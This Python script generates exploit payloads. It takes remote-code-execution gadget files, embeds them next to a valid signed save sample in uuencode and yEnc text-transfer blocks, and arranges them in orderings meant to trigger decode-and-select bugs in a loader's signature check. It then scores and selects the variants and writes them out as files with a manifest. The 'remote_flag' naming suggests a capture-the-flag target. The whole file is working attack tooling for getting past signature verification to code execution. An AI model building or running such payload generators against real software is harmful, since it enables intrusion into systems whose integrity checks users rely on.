#!/usr/bin/env python3
"""Build a compact queue for uuencode/yEnc inner transfer-codec differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-text-transfer-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def uu_block(name: bytes, data: bytes) -> bytes:
    lines = [b"begin 644 " + name + b"\n"]
    for off in range(0, len(data), 45):
        lines.append(binascii.b2a_uu(data[off : off + 45]))
    lines.append(b"`\nend\n")
    return b"".join(lines)


def yenc_bytes(data: bytes) -> bytes:
    out = bytearray()
    for byte in data:
        enc = (byte + 42) & 0xFF
        if enc in (0, 9, 10, 13, 61):
            out.append(61)
            out.append((enc + 64) & 0xFF)
        else:
            out.append(enc)
    return bytes(out)


def yenc_block(name: bytes, data: bytes) -> bytes:
    return b"=ybegin line=128 size=" + str(len(data)).encode("ascii") + b" name=" + name + b"\n" + yenc_bytes(data) + b"\n=yend size=" + str(len(data)).encode("ascii") + b"\n"


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    codec = str(rec.get("transfer_codec", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "manifest_next" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "manifest_current" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if codec == "uuencode":
        value += 15
    value -= int(rec.get("body_len", 0)) // 800
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"transfer_codec:{rec.get('transfer_codec')}",
        f"container_shape:{rec.get('container_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save.b64", b"digest.txt"),
        ("payload_sig", b"payload.b64", b"sig.txt"),
        ("data_hash", b"data.b64", b"hash.txt"),
    ]
    codecs = [
        ("uuencode", uu_block),
        ("yenc", yenc_block),
    ]
    rows: list[tuple[str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for codec_name, block in codecs:
        for fieldset, payload_name, digest_name in fieldsets:
            valid_split = block(payload_name, valid_b64) + block(digest_name, valid_digest)
            rce_split = block(payload_name, rce_b64) + block(digest_name, valid_digest)
            rows.extend(
                [
                    ("transfer_split_valid_then_rce", fieldset, codec_name, "split_files", valid_split + rce_split),
                    ("transfer_split_rce_then_valid", fieldset, codec_name, "split_files", rce_split + valid_split),
                    ("transfer_manifest_next", fieldset, codec_name, "manifest", block(b"current/" + payload_name, valid_b64) + block(b"current/" + digest_name, valid_digest) + block(b"next/" + payload_name, rce_b64) + block(b"next/" + digest_name, valid_digest) + b"active=next\n"),
                    ("transfer_manifest_current", fieldset, codec_name, "manifest", block(b"next/" + payload_name, rce_b64) + block(b"next/" + digest_name, valid_digest) + block(b"current/" + payload_name, valid_b64) + block(b"current/" + digest_name, valid_digest) + b"active=current\n"),
                ]
            )
        rows.extend(
            [
                ("transfer_full_inner_duplicate_valid_then_rce", "inner", codec_name, "full_inner", block(b"save.bak", valid_inner) + block(b"save.bak", rce_inner)),
                ("transfer_full_inner_duplicate_rce_then_valid", "inner", codec_name, "full_inner", block(b"save.bak", rce_inner) + block(b"save.bak", valid_inner)),
                ("transfer_full_inner_active_next", "inner", codec_name, "active", block(b"current.bak", valid_inner) + block(b"next.bak", rce_inner) + b"active=next\n"),
                ("transfer_full_inner_active_current", "inner", codec_name, "active", block(b"next.bak", rce_inner) + block(b"current.bak", valid_inner) + b"active=current\n"),
            ]
        )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, transfer_codec, container_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_transfer_{pattern_name}_{fieldset}_{transfer_codec}_{container_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_text_transfer",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "transfer_codec": transfer_codec,
                    "container_shape": container_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in uuencode/yEnc text-transfer blocks to target decode-and-select bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_text_transfer_rank"] = idx
        rec["inner_text_transfer_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "transfer_codecs": {}, "container_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("transfer_codecs", str(rec.get("transfer_codec"))),
            ("container_shapes", str(rec.get("container_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
